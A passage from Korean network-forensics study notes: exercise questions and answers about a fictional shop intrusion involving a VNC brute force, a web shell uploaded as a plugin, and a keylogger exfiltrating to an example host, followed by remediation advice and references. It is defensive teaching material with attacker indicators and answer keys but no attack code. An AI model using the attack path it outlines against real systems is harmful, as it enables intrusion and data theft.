    그 세션들은 **ECDHE** 키 교환(`0xc02f`)을 써서 세션 키가 서버 개인키로 전달되지 않아요(전방 비밀성). 대신 웹 로그의 `POST /admin/plugins/upload`와 `?activated=gallery-lite`, 같은 시각 VNC 키 입력(관리자 로그인), pcap에서 꺼낸 `gallery-lite.zip`(그 안의 `cache.php`), 이후 외부에서 `cache.php`를 쓴 기록을 엮어서 입증해요.

**문제 3. (처음 발견)** 혜진 님이 "가게를 공개하지도 않았는데 어떻게 찾았냐"고 물어요. 증거로 어떻게 답할까요?

??? success "정답과 해설"
    바깥 NetFlow에 02:10~02:21 `198.51.100.66`이 공인 주소의 196개 포트에 SYN을 보낸 **포트 스캔**&#8203;이 있고, 응답한 건 80·443·5900뿐이었어요. 같은 주소가 14분 뒤부터 5900번에 비밀번호 대입을 했어요. 가게 이름이나 도메인이 아니라 **인터넷 주소를 훑다가 열린 VNC 포트**&#8203;를 찾은 것으로 보여요.

**문제 4. (키로거 범위)** 키로거 업로드는 언제부터 언제까지였고, 무엇을 해야 할까요?

??? success "정답과 해설"
    11-24 06:41부터 증거가 끝나는 11-25 05:30까지 8번 이어졌어요(설정상 30분마다지만 입력이 없으면 건너뛴 것으로 보여요). 그 기간 이 PC에서 친 **모든 비밀번호**(쇼핑몰 관리자, 메일, 기타)를 바꾸고, PC는 다시 설치하는 게 안전해요. 업로드 주소 `logs.telemetry-sync.example`/`198.51.100.88`은 차단과 지표 공유 대상이에요(5.10강의 차단 시점, 5.11강의 공유 규칙을 함께 생각해요).

**문제 5. (시각 맞추기)** 웹 로그의 유출 요청 시각은 13:41:26인데 응답은 3초 가까이 걸렸어요. 로그 시각은 요청 시작일까요, 끝일까요? 어떻게 확인할까요?

??? success "정답과 해설"
    아파치 기본 로그의 시각은 **요청을 받은 시각**&#8203;이에요(`%t`). 이 실습 서버도 같은 초를 남겼어요. pcap에서 그 연결의 SYN(13:41:26.306), 요청(26.310), FIN(29.207)을 보면 로그 시각이 시작 쪽과 맞는다는 걸 확인할 수 있어요(질문 20). 증거마다 시각의 의미를 확인하고 타임라인에 적어 둬요.

**문제 6. (재발 방지)** 이 가게가 고쳐야 할 것을 다섯 가지 꼽아 보세요.

??? success "정답과 해설"
    예를 들면 ① 쓰지 않는 **포트 포워딩 삭제**(원격 관리가 필요하면 VPN 뒤로), ② VNC 같은 원격 접속에 **강한 비밀번호와 다중 인증**, ③ 쇼핑몰 관리자에 **다중 인증**(내부 주소 제한만으로는 부족), ④ **카드 번호 평문 저장 금지**, 오래된 주문 자료 삭제, ⑤ 서버의 **오래된 암호 스위트(RSA 키 교환) 제거**, 플러그인 업로드 제한과 파일 무결성 감시, 로그에 User-Agent 추가 등이에요.

## 참고 자료 { #references }

- 작업 환경에서 쓴 도구: nfdump·nfpcapd 1.7.3, tcpdump, mergecap·editcap(Wireshark 4.2.2), tshark 4.2.2, curl, 파이썬 3.13. 실행 결과는 2026-12-14(KST)에 얻었습니다.
- RFC 6143, [The Remote Framebuffer Protocol](https://www.rfc-editor.org/rfc/rfc6143)(VNC). 확인: 2026-12-14.
- Wireshark, [TLS 복호화](https://wiki.wireshark.org/TLS)(RSA 키, 키 로그 파일). 확인: 2026-12-14.
- nfdump, [nfdump(1)](https://github.com/phaag/nfdump). 확인: 2026-12-14.
- PCI Security Standards Council, [PCI DSS](https://www.pcisecuritystandards.org/standards/pci-dss/)(저장된 카드 정보 보호). 확인: 2026-12-14.
- 이 시리즈의 [3.2강](../part-3/netflow-collection-and-limits.md)(NetFlow 수집과 활성 만료), [3.3강](../part-3/nfcapd-nfdump.md)(nfdump), [3.6강](../part-3/lab-merge-and-reduce.md)(중복 흐름), [5.4강](tls-decryption.md)(TLS 복호화), [5.7강](tls-inspection.md)(TLS 검사), [5.11강](threat-intel-sharing.md)(지표 공유).

!!! note "이 페이지에 대하여"
    여러 학습 자료를 바탕으로 직접 다시 쓴 개인 학습 노트입니다. 실습은 이 페이지의 스크립트로 직접 실행했습니다. 사례와 이름, 주소는 가상이고, 카드 번호는 공개된 테스트 번호입니다.
